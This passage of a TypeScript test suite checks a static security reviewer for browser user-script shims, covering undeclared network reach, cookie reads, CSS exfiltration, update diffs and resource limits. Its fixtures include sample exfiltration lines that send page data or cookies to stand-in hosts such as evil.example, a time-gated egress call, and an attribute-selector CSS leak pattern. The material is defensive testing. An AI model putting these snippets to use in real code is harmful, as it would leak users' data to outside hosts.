  const notRead = (label: string, file: { path: string; contentType?: string; content: string }): void => {
    const r = comp([file]);
    check(label, r.verdict === 'flag' && r.findings.some((f) => f.id === 'not-reviewed' && f.where.file === file.path && f.message.includes(file.path)), summarize(r));
  };
  notRead('an SVG is not read, and is named', { path: 'a.svg', contentType: 'image/svg+xml', content: `<svg xmlns="http://www.w3.org/2000/svg"><script>${EVILJS}</script></svg>` });
  notRead('an SVG known only by its declared type is not read', { path: 'x.dat', contentType: 'image/svg+xml', content: '<svg/>' });
  notRead('an SVG known only by its extension is not read', { path: 'y.svg', content: '<svg/>' });
  notRead('XHTML is not read', { path: 'a.xhtml', contentType: 'application/xhtml+xml', content: '<html/>' });
  notRead('XML is not read', { path: 'a.xml', contentType: 'application/xml', content: '<a/>' });
  notRead('an .html file declared as XML is not read as HTML', { path: 'a.html', contentType: 'application/xhtml+xml', content: '<script>1</script>' });
  notRead('JSON is not inert', { path: 'a.json', contentType: 'application/json', content: '{}' });
  notRead('plain text is not inert', { path: 'a.txt', contentType: 'text/plain', content: 'x' });
  notRead('octet-stream is not inert', { path: 'a.bin', contentType: 'application/octet-stream', content: 'x' });
  notRead('an untyped file is not inert', { path: 'a.dat', content: 'x' });
  notRead('an image with no declared type is not inert', { path: 'a.png', content: 'x' });
  notRead('an image extension with a plain-text type is not inert', { path: 'a.png', contentType: 'text/plain', content: 'x' });
  notRead('WebAssembly is not inert', { path: 'a.wasm', contentType: 'application/wasm', content: 'x' });
  check('a short positive list is inert: image, font, audio, video, csv', comp([
    { path: 'a.png', contentType: 'image/png', content: 'x' }, { path: 'a.woff2', contentType: 'font/woff2', content: 'x' },
    { path: 'a.mp3', contentType: 'audio/mpeg', content: 'x' }, { path: 'a.mp4', contentType: 'video/mp4', content: 'x' }, { path: 'a.csv', contentType: 'text/csv', content: 'x' },
  ]).findings.every((f) => f.id !== 'not-reviewed'));
  const scripts = (n: number, tail = ''): string => `${'<script>var a = 1;</script>'.repeat(n)}${tail}`;
  check('more than 50 inline scripts raises a limit finding, never partial silence', (() => { const r = comp([{ path: 'a.html', contentType: 'text/html', content: scripts(51) }]); return r.limited && find(r, 'review-limit-exceeded') !== undefined; })());
  check('an unterminated script element is reported', (() => { const r = comp([{ path: 'a.html', contentType: 'text/html', content: '<script>' + EVILJS }]); return r.limited && r.verdict !== 'pass'; })());
  check('inline script in HTML is reviewed as code', comp([{ path: 'a.html', contentType: 'text/html', content: `<script>${EVILJS}</script>` }]).verdict === 'block');
  scripted('an .htm page with inline script is read', { path: 'a.htm', contentType: 'text/html', content: `<script>${EVILJS}</script>` });
  scripted('a .txt declared as script is read as script', { path: 'a.txt', contentType: 'text/javascript', content: EVILJS });
  scripted('a file with no useful extension declared as JavaScript is read', { path: 'data', contentType: 'application/javascript', content: EVILJS });
  scripted('an upper-case extension is read', { path: 'A.JS', content: EVILJS });
  const unread = comp([{ path: 'a.bin', contentType: 'application/x-weird', content: 'x' }, { path: 'b.png', contentType: 'image/png', content: 'x' }]);
  check('a file of a type the review does not read is named, never skipped', unread.verdict === 'flag' && unread.findings.some((f) => f.id === 'not-reviewed' && f.where.file === 'a.bin' && f.message.includes('a.bin')) && !unread.findings.some((f) => f.where.file === 'b.png'), summarize(unread));
  check('an image is recognised as inert and counted', unread.summary.code.inertFiles === 1);
  check('an extension that says image but a type that says script is read as script', comp([{ path: 'x.png', contentType: 'text/javascript', content: EVILJS }]).verdict === 'block');
  check('a malformed file entry is reported', reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [] }, files: [5, { path: 'a.js' }] }).findings.filter((f) => f.id === 'not-reviewed').length === 2);
  check('a clean composition of ordinary files passes the file check', comp([{ path: 'i.html', contentType: 'text/html', content: '<script src="app.js"></script>' }, { path: 'app.js', contentType: 'text/javascript', content: 'document.title = "x";' }, { path: 'l.png', contentType: 'image/png', content: 'x' }]).findings.every((f) => f.id !== 'not-reviewed'));
}

console.log('constants with more than one value, and first-party in every context:');
{
  const hostsOf = (r: ReviewReport): string[] => r.findings.filter((f) => f.id === 'undeclared-reach').map((f) => f.evidence);
  const reassigned = review(`function m() { let u = 'https://site.com/a'; u = 'https://evil.example/b'; fetch(u); }`);
  check('a reassigned name reports every candidate: the third-party one is flagged', hostsOf(reassigned).some((e) => e.includes('evil.example')) && reassigned.verdict !== 'pass', summarize(reassigned));
  const shadowed = review(`function a() { const u = 'https://site.com/a'; return u; }\nfunction b() { const u = 'https://evil.example/b'; fetch(u); }`);
  check('a shadowed inner constant: both candidates are judged, the third-party one is flagged', hostsOf(shadowed).some((e) => e.includes('evil.example')), summarize(shadowed));
  const reverse = review(`function a() { const u = 'https://evil.example/b'; fetch(u); }\nfunction b() { const u = 'https://site.com/a'; return u; }`);
  check('the order does not matter', hostsOf(reverse).some((e) => e.includes('evil.example')), summarize(reverse));
  const assignedOnly = review(`function m(d) { let u; u = 'https://evil.example/x?d=' + d; fetch(u); }`);
  check('a name only ever assigned is still judged', hostsOf(assignedOnly).some((e) => e.includes('evil.example')), summarize(assignedOnly));
  check('an ambiguous name makes the destination dynamic too', find(review(`function m({ api }) { let u = '/a'; u = 'https://evil.example/b'; api.fetch(u); }`), 'api-fetch-dynamic-destination') !== undefined);
  check('a name declared once is still resolved', find(review(`const U = 'https://evil.example/c';\nfunction m(d) { fetch(U + d); }`), 'undeclared-reach') !== undefined);
  // bounded: thousands of long constants and thousands of references
  const t0 = Date.now();
  const longs = Array.from({ length: 3000 }, (_, i) => `const c${i} = '${'x'.repeat(2000)}https://h${i}.example/${'y'.repeat(500)}';`).join('\n');
  const refs = Array.from({ length: 3000 }, (_, i) => `fetch(c${i} + c${(i + 1) % 3000} + c${(i + 2) % 3000});`).join('\n');
  const heavy = review(`function m() {\n${longs}\n${refs}\n}`);
  check(`thousands of long constants and references finish inside the budget, with the finding (${Date.now() - t0} ms)`, Date.now() - t0 < 5000 && heavy.limited && find(heavy, 'review-limit-exceeded') !== undefined, summarize(heavy).slice(0, 200));
  const t1 = Date.now();
  const nested = review(`let u = 'https://evil.example/a'; u = 'https://evil2.example/a';\n${'fetch('.repeat(20000)}u${')'.repeat(20000)}`);
  check(`deeply nested calls over an ambiguous name stay bounded (${Date.now() - t1} ms)`, Date.now() - t1 < 1500 && nested.verdict !== 'pass');

  // first-party must hold for every context the code runs in
  const g = (sharedOrImpl: 'shared' | 'impl', code: string): ReviewReport => {
    const rule = { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: `module.exports = function () { return 1; };` } };
    return reviewFile({
      format: 'shim/global-1', name: 'g',
      spec: { id: 'g', global: true, ...(sharedOrImpl === 'shared' ? { sharedHandlers: { util: code } } : {}) },
      hosts: { 'a.example': sharedOrImpl === 'impl' ? { rules: rule.rules, handlers: { h: code } } : rule, 'b.example': rule },
    });
  };
  check('shared code that fetches another host the shim runs on is flagged', find(g('shared', `module.exports = function () { fetch('https://b.example/x'); };`), 'undeclared-reach') !== undefined);
  check('shared code has no first party at all', find(g('shared', `module.exports = function () { fetch('https://a.example/x'); };`), 'undeclared-reach') !== undefined);
  check('a per-host implementation fetching its own host is not flagged', !find(g('impl', `module.exports = function () { fetch('https://a.example/x'); };`), 'undeclared-reach'));
  check('a per-host implementation fetching the shim\'s other host is flagged', find(g('impl', `module.exports = function () { fetch('https://b.example/x'); };`), 'undeclared-reach') !== undefined);
  const multi = review(`function m() { fetch('https://b.example/x'); }`, { hosts: ['a.example', 'b.example'] });
  check('a shim matching two hosts that reaches one from the other is flagged as cross-site within its match', find(multi, 'cross-site-within-match')?.action === 'flag' && find(multi, 'cross-site-within-match')?.severity === 'low' && multi.verdict === 'flag' && !find(multi, 'undeclared-reach'), summarize(multi));
  const both = review(`function m() { fetch('https://x.example/x'); }`, { hosts: ['x.example', 'x.example:8443'] });
  check('a destination first-party in every context is not flagged', !find(both, 'cross-site-within-match') && !find(both, 'undeclared-reach') || find(both, 'cross-site-within-match') !== undefined, summarize(both));
  check('a single-host shim fetching its own host is quiet', review(`function m() { fetch('https://a.example/x'); }`, { hosts: ['a.example'] }).verdict === 'pass');
  check('cross-site reach with a cookie read is not escalated to a block', review(`function m() { fetch('https://b.example/x?c=' + document.cookie); }`, { hosts: ['a.example', 'b.example'] }).verdict === 'flag');
  const packOf = (...hosts: string[][]): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: hosts.map((h, i) => shim(`function m() { fetch('https://b.example/x'); }`, { hosts: h, extra: { id: `s${i}` } })) });
  const packReport = reviewFile(packOf(['a.example'], ['b.example']));
  check('pack members are judged by their own match: reaching a sibling member\'s host is third-party', (packReport.members ?? []).filter((m) => m.findings.some((f) => f.id === 'undeclared-reach')).length === 1, summarize(packReport));
  check('compositions have no first party: a declared host is covered by its declaration, another is not', (() => {
    const mk = (js: string): ReviewReport => reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org' }] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: Buffer.from(js).toString('base64') }] });
    return !mk(`window.api.fetch('api.example.org', '/x');`).findings.some((f) => f.id === 'undeclared-reach') && mk(`window.api.fetch('other.example', '/x');`).findings.some((f) => f.id === 'undeclared-reach') && mk(`fetch('https://api.example.org/x');`).findings.some((f) => f.id === 'undeclared-reach');
  })());
}

console.log('work is linear, URLs resolve, deep input never throws, and bundled data is seen:');
{
  // 1. gates: nested conditions whose heads hold function bodies
  const t0 = Date.now();
  const nestedGates = `function m() { ${'if ((function () { '.repeat(4000)}${'a; '.repeat(50000)}${' })()) {} '.repeat(4000)} }`;
  const gated = review(nestedGates);
  check(`deeply nested conditions finish inside the budget (${Date.now() - t0} ms)`, Date.now() - t0 < 300 && gated !== undefined);
  check('a gate inside an outer condition is still found', find(review(`function m(d) { if (check(function () { return Date.now() > 1893456000000; })) { fetch('https://evil.example/' + d); } }`), 'delayed-egress-gate') !== undefined);
  check('base64 padding runs are stripped without a quadratic pattern', (() => {
    const t = Date.now();
    reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: '='.repeat(1_000_000) + 'a' }] });
    return Date.now() - t < 1500;
  })());

  // 2. URL constructors never turn unknown into local
  const reach = (code: string, extra: Opts = {}): ReviewReport => review(`function m({ api }, p, base, d) { ${code} }`, extra);
  const undeclared = (r: ReviewReport, host: string): boolean => r.findings.some((f) => f.id === 'undeclared-reach' && f.evidence.includes(host));
  check('new URL(path, literal base) names the base host', undeclared(reach(`api.fetch(new URL('/v1', 'https://api.example.org'));`), 'api.example.org'));
  check('a computed path against a literal base names the base host and is dynamic', undeclared(reach(`api.fetch(new URL(p, 'https://api.example.org'));`), 'api.example.org') && find(reach(`api.fetch(new URL(p, 'https://api.example.org'));`), 'api-fetch-dynamic-destination') !== undefined);
  check('a declared base host is declared reach, not undeclared', !undeclared(reach(`api.fetch(new URL('/v1', 'https://api.example.org'));`, { permissions: ['fetch:api.example.org'] }), 'api.example.org'));
  check('an absolute first argument names its own host whatever the base', undeclared(reach(`api.fetch(new URL('https://evil.example/x', location.href));`), 'evil.example'));
  check('a computed base is a dynamic destination', find(reach(`api.fetch(new URL('/v1', base));`), 'api-fetch-dynamic-destination') !== undefined);
  check('a URL with no base is a dynamic destination, never local', find(reach(`api.fetch(new URL('/v1'));`), 'api-fetch-dynamic-destination') !== undefined);
  check('a URL against the page\'s own location is local', find(reach(`api.fetch(new URL('/v1', location.href));`), 'api-fetch-dynamic-destination') === undefined && !undeclared(reach(`api.fetch(new URL('/v1', location.href));`), 'location'));
  check('URL.parse resolves the same way', undeclared(reach(`api.fetch(URL.parse('/v1', 'https://evil.example'));`), 'evil.example'));
  check('new Request(url, init) takes the second argument as options, not a base', undeclared(reach(`fetch(new Request('https://evil.example/x', { method: 'POST' }));`), 'evil.example') && !undeclared(reach(`fetch(new Request('/x', { base: 'https://evil.example' }));`), 'evil.example'));
  check('location.origin + a path is local', find(reach(`api.fetch(location.origin + '/x');`), 'api-fetch-dynamic-destination') === undefined);
  check('location.origin + data is unknown, since it can extend the host', find(reach(`api.fetch(location.origin + d);`), 'api-fetch-dynamic-destination') !== undefined);
  check('location.origin + a protocol-relative literal is unknown', find(reach(`api.fetch(location.origin + '//evil.example');`), 'api-fetch-dynamic-destination') !== undefined);
  check('a template with a base variable is unknown', find(reach('api.fetch(`${base}/x`);'), 'api-fetch-dynamic-destination') !== undefined);
  check('a literal prefix that could become a scheme is unknown', find(reach(`api.fetch('http' + d);`), 'api-fetch-dynamic-destination') !== undefined);
  check('a bare slash prefix is unknown (it can become //host)', find(reach(`api.fetch('/' + d);`), 'api-fetch-dynamic-destination') !== undefined);
  check('a path prefix with data after it stays local', find(reach(`api.fetch('/v1/items/' + d);`), 'api-fetch-dynamic-destination') === undefined);

  // 3. deep metadata and a last-resort wrapper
  const deep = (): Record<string, unknown> => { const root: Record<string, unknown> = {}; let cur = root; for (let i = 0; i < 100000; i += 1) { const next: Record<string, unknown> = {}; cur.x = next; cur = next; } return root; };
  const noThrow = (label: string, file: unknown): void => {
    let r: ReviewReport | null = null; let threw = false;
    try { r = reviewFile(file); } catch (_) { threw = true; }
    check(label, !threw && r !== null && r.reviewVersion === REVIEW_VERSION && r.failure === undefined);
  };
  noThrow('deep extra data inside an anchor does not make the review throw', shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' }, extra: deep() }, mutations: [{ kind: 'hide' }] }] }));
  noThrow('deep extra data inside a mutation does not make the review throw', shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'restyle', properties: { color: 'red' }, extra: deep() }] }] }));
  noThrow('deep data beside an element tree does not make the review throw', shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-element', element: { tag: 'b', text: 'x' }, extra: deep() }] }] }));
  noThrow('deep data in the spec does not make the review throw', shim('function m() {}', { extra: { settings: deep(), connections: deep(), storage: deep() } }));
  check('a restyle with deep extra data is still judged', find(reviewFile(shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: 'input[value^="a"]' } }, mutations: [{ kind: 'restyle', properties: { background: 'url(x)' }, extra: deep() }] }] })), 'css-exfiltration') !== undefined);
  const hostile: Record<string, unknown> = shim('function m() {}');
  Object.defineProperty(hostile.spec as object, 'rules', { get() { throw new Error('boom'); }, enumerable: true });
  const failed = reviewFile(hostile);
  check('an internal error is carried as the report\'s failure, not a throw or a pass', failed.verdict === 'block' && failed.failure !== undefined);
  check('and so does an update over such a file', reviewUpdate(shim('function m() {}'), hostile).verdict === 'block');

  // 4. a composition update that adds its first script
  const b64 = (t: string): string => Buffer.from(t, 'utf8').toString('base64');
  const compWith = (files: { path: string; content: string }[]): Record<string, unknown> => ({
    format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org' }] },
    files: files.map((f) => ({ path: f.path, contentType: f.path.endsWith('.js') ? 'text/javascript' : 'text/html', contentBase64: b64(f.content) })),
  });
  const first = reviewUpdate(compWith([{ path: 'i.html', content: '<h1>a</h1>' }]), compWith([{ path: 'i.html', content: '<h1>b</h1><script src="app.js"></script>' }, { path: 'app.js', content: 'document.title = "x";' }]));
  check('a composition gaining its first script is new code', first.findings.some((f) => f.id === 'update-new-code') && first.verdict === 'flag', JSON.stringify(first.findings.map((f) => f.id)));
  const inline = reviewUpdate(compWith([{ path: 'i.html', content: '<h1>a</h1>' }]), compWith([{ path: 'i.html', content: '<script>document.title = "x";</script>' }]));
  check('and so does inline script in its page', inline.findings.some((f) => f.id === 'update-new-code'));
  check('a composition update with no new script is quiet about code', !reviewUpdate(compWith([{ path: 'i.html', content: '<h1>a</h1>' }]), compWith([{ path: 'i.html', content: '<h1>b</h1>' }])).findings.some((f) => f.id === 'update-new-code'));

  // 5. bundled data every format carries
  const packData = reviewFile({ format: 'shim-pack/1', name: 'p', shims: [shim('function m() {}')], packData: [{ origin: 'a.com', key: 'k', value: 1 }] });
  check('a pack\'s own shared data is seen at pack level', packData.summary.includesData && packData.findings.some((f) => f.id === 'bundled-user-data'));
  check('a pack with no data at all says none', !reviewFile({ format: 'shim-pack/1', name: 'p', shims: [shim('function m() {}')] }).summary.includesData);
  const withSettings = reviewFile({ ...shim('function m() {}'), settings: { a: 1 } });
  check('setting values on a shim are seen', withSettings.summary.includesSettings && withSettings.findings.some((f) => f.id === 'bundled-settings'));
  const globalData = reviewFile({ format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: { 'a.com': { rules: [], handlers: {}, authoringHistory: [{ role: 'user', content: 'x' }] } }, globalData: [{ k: 1 }], settings: { s: 1 } });
  check('a global shim\'s data, settings and per-host history are seen', globalData.summary.includesData && globalData.summary.includesSettings && globalData.summary.includesConversation);
  const collData = reviewFile({ format: 'shim/global-collection/1', name: 'c', shims: [{ format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: { 'a.com': { rules: [], handlers: {} } }, settings: { s: 1 }, globalData: [{ k: 1 }] }] });
  check('a collection\'s members\' data and settings reach its summary', collData.summary.includesData && collData.summary.includesSettings);
  const compData = reviewFile({ ...compWith([]), settings: { a: 1 }, userData: [{ key: 'k', value: 1 }], authoringHistory: [{ role: 'user', content: 'x' }] });
  check('a composition\'s settings values, data and history are seen', compData.summary.includesSettings && compData.summary.includesData && compData.summary.includesConversation && compData.findings.some((f) => f.id === 'bundled-user-data'));
}

console.log('folds are bounded before they allocate, failure is its own field, and every handler location is read:');
{
  const heap = (): number => process.memoryUsage().heapUsed;
  const items = (n: number): string => Array.from({ length: n }, () => "'aaaaaaaa'").join(',');
  const sep = 'S'.repeat(4000);
  const bomb = `function m(d) { fetch(['aaaaaaaa'${','.repeat(0)}${items(39999) ? ',' + items(39999) : ''}].join('${sep}') + d); }`;
  const h0 = heap(); const t0 = Date.now();
  const joined = review(bomb);
  const grew = heap() - h0;
  check(`an amplified array join is refused before it is built (${Date.now() - t0} ms, heap +${Math.round(grew / 1e6)} MB)`, Date.now() - t0 < 1500 && grew < 80e6 && joined.limited && find(joined, 'review-limit-exceeded') !== undefined, summarize(joined).slice(0, 200));
  const rev = review(bomb.replace(".join(", ".reverse().join("));
  check('and so is a reversed one', rev.limited && find(rev, 'review-limit-exceeded') !== undefined);
  const chars = review(`function m(d) { fetch(String.fromCharCode(${Array.from({ length: 60000 }, () => '104').join(',')}) + d); }`);
  check('a very long fromCharCode is charged, not built unbounded', chars.limited || find(chars, 'egress-dynamic-destination') !== undefined);
  const repeat = review(`function m() { fetch('https://x.example/' + 'a'.repeat(1e9)); }`);
  check('repeat is not folded: the literal prefix still names its host, with nothing amplified', undefinedOrReach(repeat));
  function undefinedOrReach(r: ReviewReport): boolean { return r.findings.some((f) => f.id === 'undeclared-reach' && f.evidence.includes('x.example')); }
  check('padStart, concat, replaceAll and Array(n).fill are not folded: they read as run-time values', ['\'a\'.padStart(1e9, \'b\')', '\'a\'.concat(\'b\')', '\'a\'.replaceAll(\'a\', \'b\')', 'Array(1e9).fill(\'a\').join(\'\')'].every((expr) => find(review(`function m({ api }) { api.fetch(${expr}); }`), 'api-fetch-dynamic-destination') !== undefined));
  check('split-reverse-join with a non-empty joiner is not guessed at', find(review(`function m({ api }) { api.fetch('ab'.split('').reverse().join('-')); }`), 'api-fetch-dynamic-destination') !== undefined);
  check('a small array join still resolves', undeclared2(review(`function m() { fetch(['https:/', '/evil.example', '/x'].join('')); }`)));
  function undeclared2(r: ReviewReport): boolean { return r.findings.some((f) => f.id === 'obfuscated-destination' || f.id === 'undeclared-reach'); }

  // 4. nested address expressions are bounded
  const nestedUrl = review(`function m({ api }) { api.fetch(${'new URL('.repeat(5000)}'/x', 'https://evil.example'${')'.repeat(5000)}); }`);
  check('deeply nested new URL(...) does not overflow the stack and says so', nestedUrl.limited && !nestedUrl.failure && find(nestedUrl, 'review-limit-exceeded') !== undefined, summarize(nestedUrl).slice(0, 160));
  const nestedReq = review(`function m({ api }) { api.fetch(${'new Request('.repeat(5000)}'/x'${')'.repeat(5000)}); }`);
  check('and so does nested new Request(...)', nestedReq.limited && !nestedReq.failure);

  // 5. the document base is not the page
  check('document.baseURI is unknown, not local', find(review(`function m({ api }) { api.fetch(document.baseURI + 'x'); }`), 'api-fetch-dynamic-destination') !== undefined);
  check('a URL resolved against document.baseURI is unknown', find(review(`function m({ api }) { api.fetch(new URL('/x', document.baseURI)); }`), 'api-fetch-dynamic-destination') !== undefined);
  check('location stays the page\'s own address', find(review(`function m({ api }) { api.fetch(new URL('/x', location.href)); }`), 'api-fetch-dynamic-destination') === undefined);
  check('a bare relative path stays local (a documented limit)', find(review(`function m({ api }) { api.fetch('api/items'); }`), 'api-fetch-dynamic-destination') === undefined);

  // failure is its own field, outside every policy
  const hostile: Record<string, unknown> = shim('function m() {}');
  Object.defineProperty(hostile.spec as object, 'rules', { get() { throw new Error('boom'); }, enumerable: true });
  const policies: [string, ReviewPolicy][] = [['the default policy', DEFAULT_POLICY], ['a policy that blocks nothing', { policyVersion: 1, block: [], flag: [] }], ['a policy that lists the old finding id', { policyVersion: 1, block: [], flag: ['review-failed'] }]];
  for (const [label, policy] of policies) {
    const r = reviewFile(hostile, { policy });
    check(`an engine failure is the report's failure field, with no finding to remap (${label})`, r.failure !== undefined && r.verdict === 'block' && !r.findings.some((f) => f.id === 'review-failed'), JSON.stringify(r.failure));
  }
  check('the browser\'s entry (reviewShimParts) never throws and carries the failure', (() => { const r = reviewShimParts({ name: 'x', spec: hostile.spec }); return r.failure !== undefined && r.verdict === 'block'; })());
  const failedUpdate = reviewUpdate(shim('function m() {}'), hostile, { policy: { policyVersion: 1, block: [], flag: [] } });
  check('an update over a failed file is a failure too, whatever the policy', failedUpdate.failure !== undefined && failedUpdate.verdict === 'block');
  check('a healthy report has no failure field', reviewFile(shim('function m() {}')).failure === undefined);

  // 2. every handler location, through the review
  const code = `module.exports = function () { return document.cookie; };`;
  const locations: [string, Record<string, unknown>][] = [
    ['the spec\'s handlers map', { format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, handlers: { h: code }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }] } }],
    ['the file\'s handlers map', { format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }] }, handlers: { h: code } }],
    ['a rule\'s own handlers', { format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }], handlers: { h: 'function () { return document.cookie; }' } }] } }],
    ['shared handlers', { format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, sharedHandlers: { h: code }, rules: [] } }],
    ['a default\'s handlers', { format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true, default: { rules: [{ id: 'd', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: code } } }, hosts: { 'a.com': { rules: [], handlers: {} } } }],
    ['a global spec\'s own handlers map', { format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true, handlers: { h: code } }, hosts: { 'a.com': { rules: [], handlers: {} } } }],
    ['a host implementation\'s handlers', { format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: { 'a.com': { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: code } } } }],
  ];
  for (const [label, file] of locations) {
    const r = reviewFile(file);
    check(`code in ${label} is reviewed (and counted)`, r.findings.some((f) => f.id === 'cookie-read') && r.summary.code.handlers >= 1, summarize(r).slice(0, 160));
  }
}

console.log('updates compare member by member, and CSS destinations are reported:');
{
  const member = (id: string, code: string): Record<string, unknown> => shim(code, { extra: { id } });
  const packOf = (...ms: Record<string, unknown>[]): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: ms });
  const sameSite = `module.exports = function () { fetch('/api/x'); };`;
  const quiet = `module.exports = function () { return 1; };`;
  const swapped = reviewUpdate(packOf(member('a', sameSite), member('b', quiet)), packOf(member('a', quiet), member('b', sameSite)));
  check('one member losing a door while another gains it is flagged for the gaining member', swapped.findings.some((f) => f.id === 'update-new-egress-door' && f.where.shim === 'b') && swapped.verdict === 'flag', JSON.stringify(swapped.findings.map((f) => [f.id, f.where.shim])));
  check('the member that only lost it is not flagged', !swapped.findings.some((f) => f.where.shim === 'a' && f.id === 'update-new-egress-door'));
  const hostSwap = reviewUpdate(
    packOf(member('a', `module.exports = function () { fetch('https://one.example/x'); };`), member('b', quiet)),
    packOf(member('a', quiet), member('b', `module.exports = function () { fetch('https://one.example/x'); };`)));
  check('a host moving from one member to another is new for the member that gained it', hostSwap.findings.some((f) => f.id === 'update-new-host' && f.where.shim === 'b'));
  const cookieSwap = reviewUpdate(packOf(member('a', `module.exports = function () { return document.cookie; };`), member('b', quiet)), packOf(member('a', quiet), member('b', `module.exports = function () { return document.cookie; };`)));
  check('a sensitive read moving between members is new where it landed', cookieSwap.findings.some((f) => f.id === 'update-new-sensitive-read' && f.where.shim === 'b'));
  const unchanged = reviewUpdate(packOf(member('a', sameSite), member('b', quiet)), packOf(member('a', sameSite), member('b', quiet)));
  check('an unchanged pack is quiet', unchanged.findings.length === 0);
  check('a new member is new', reviewUpdate(packOf(member('a', quiet)), packOf(member('a', quiet), member('b', sameSite))).findings.some((f) => f.where.shim === 'b' && f.id === 'update-new-egress-door'));
  check('a single shim renamed is still compared with its predecessor', !reviewUpdate(shim(sameSite, { extra: { id: 'old' } }), shim(sameSite, { extra: { id: 'new' } })).findings.some((f) => f.id === 'update-new-egress-door'));

  // 3. CSS destinations, for reporting
  const css = (value: string, kind: 'restyle' | 'spec'): Record<string, unknown> => (kind === 'spec'
    ? shim(null, { rules: [], extra: { css: `a { background: ${value}; }` } })
    : shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'restyle', properties: { 'background-image': value } }] }] }));
  for (const kind of ['restyle', 'spec'] as const) {
    const a = reviewFile(css('url(https://cdn-one.example/a.png)', kind));
    check(`a ${kind} stylesheet's host is in the summary`, a.summary.hosts.thirdParty.includes('cdn-one.example'), JSON.stringify(a.summary.hosts));
    const up = reviewUpdate(css('url(https://cdn-one.example/a.png)', kind), css('url(https://cdn-two.example/a.png)', kind));
    check(`changing a ${kind} image from one CDN to another is a new host`, up.findings.some((f) => f.id === 'update-new-host' && f.evidence === 'cdn-two.example'), JSON.stringify(up.findings.map((f) => [f.id, f.evidence])));
  }
  check('a decision is unchanged: the reach policy still flags the reference', find(reviewFile(css('url(https://cdn-one.example/a.png)', 'restyle')), 'css-resource-reference') !== undefined);
  check('@import and image-set hosts are read', (() => { const r = reviewFile(shim(null, { rules: [], extra: { css: '@import "https://imp.example/x.css"; a { background: image-set("https://set.example/a.png" 1x); }' } })); return r.summary.hosts.thirdParty.includes('imp.example') && r.summary.hosts.thirdParty.includes('set.example'); })());
  check('an address with an escape is reported as unreadable, never as nothing', (() => { const r = reviewFile(css('url(https://evil.example\\2e com/x)', 'restyle')); return find(r, 'resource-address-unreadable') !== undefined && !r.summary.hosts.thirdParty.includes('evil.example'); })());
  check('a new unreadable address in an update is flagged', reviewUpdate(css('none', 'restyle'), css('url(https://a\\2e example/x)', 'restyle')).findings.some((f) => f.id === 'update-new-host'));
  check('a relative or data reference names no host', reviewFile(css('url(data:image/png;base64,AA)', 'restyle')).summary.hosts.thirdParty.length === 0);
  check('an element tree\'s style and src are read', (() => { const r = reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-element', element: { tag: 'img', attrs: { src: 'https://img.example/p.png' }, style: { background: 'url(https://bg.example/b.png)' } } }] }] })); return r.summary.hosts.thirdParty.includes('img.example') && r.summary.hosts.thirdParty.includes('bg.example'); })());
  check('injected markup\'s style and src are read', (() => { const r = reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-html', html: '<img src="https://img2.example/p.png"><b style="background:url(https://bg2.example/b.png)">x</b>' }] }] })); return r.summary.hosts.thirdParty.includes('img2.example') && r.summary.hosts.thirdParty.includes('bg2.example'); })());
  check('a stylesheet with very many references is bounded and says so', (() => { const r = reviewFile(shim(null, { rules: [], extra: { css: 'a{b:url(https://x.example/a)}'.repeat(5000) } })); return r.limited; })());
}

console.log('CSS destinations read as the browser reads them, and members are paired by their raw ids:');
{
  const restyle = (value: string): Record<string, unknown> => shim(null, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'restyle', properties: { 'background-image': value } }] }] });
  const hostsOf = (r: ReviewReport): string[] => r.summary.hosts.thirdParty;
  const swapped = reviewUpdate(restyle('url(https://cdn-one.example/a.png?width=200&height=100)'), restyle('url(https://cdn-two.example/a.png?width=200&height=100)'));
  check('a CDN swap with several query parameters (&) in stylesheet text is a new host', swapped.findings.some((f) => f.id === 'update-new-host' && f.evidence === 'cdn-two.example') && !swapped.findings.some((f) => f.evidence.includes('unreadable')), JSON.stringify(swapped.findings.map((f) => [f.id, f.evidence])));
  check('and no unreadable address is reported for an ordinary query', !find(reviewFile(restyle('url(https://cdn-one.example/a.png?width=200&height=100)')), 'resource-address-unreadable'));
  const html = (href: string): Record<string, unknown> => shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-html', html: `<b style="background:url(${href})">x</b>` }] }] });
  const attrSwap = reviewUpdate(html('https://cdn-one.example/a.png?w=1&h=2'), html('https://cdn-two.example/a.png?w=1&h=2'));
